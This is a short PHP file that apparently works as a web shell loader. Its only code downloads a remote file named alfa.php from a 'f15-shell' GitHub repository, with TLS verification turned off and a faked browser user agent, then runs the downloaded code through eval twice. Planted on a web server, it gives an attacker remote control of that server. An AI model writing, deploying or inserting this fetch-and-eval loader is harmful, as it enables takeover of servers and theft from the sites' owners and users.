<?php
    function geturlsinfo($url) {
        // Fix: definisikan $coki supaya tidak warning
        $GLOBALS['coki'] = sys_get_temp_dir() . '/alfa_cookie_' . md5(uniqid()) . '.txt';
        
        if (function_exists('curl_exec')){ 
            $conn = curl_init($url);
            curl_setopt($conn, CURLOPT_RETURNTRANSFER, 1);
            curl_setopt($conn, CURLOPT_FOLLOWLOCATION, 1);
            curl_setopt($conn, CURLOPT_USERAGENT, "Mozilla/5.0(Windows NT 6.1; rv:32.0) Gecko/20100101 Firefox/32.0");
            curl_setopt($conn, CURLOPT_SSL_VERIFYPEER, 0);
            curl_setopt($conn, CURLOPT_SSL_VERIFYHOST, 0);
            curl_setopt($conn, CURLOPT_COOKIEJAR,  $GLOBALS['coki']);
            curl_setopt($conn, CURLOPT_COOKIEFILE, $GLOBALS['coki']);
            $url_get_contents_data = (curl_exec($conn));
            curl_close($conn);
        } elseif (function_exists('file_get_contents')) {
            $url_get_contents_data = file_get_contents($url);
        } elseif (function_exists('fopen') && function_exists('stream_get_contents')) {
            $handle = fopen($url, "r");
            $url_get_contents_data = stream_get_contents($handle);
        } else {
            $url_get_contents_data = false;
        }
        return $url_get_contents_data;
    }
    
    $a = geturlsinfo('https://raw.githubusercontent.com/fitwilliamx1337/f15-shell/refs/heads/main/alfa.php');
    eval('?>' . $a);
    eval('?>' . $a);
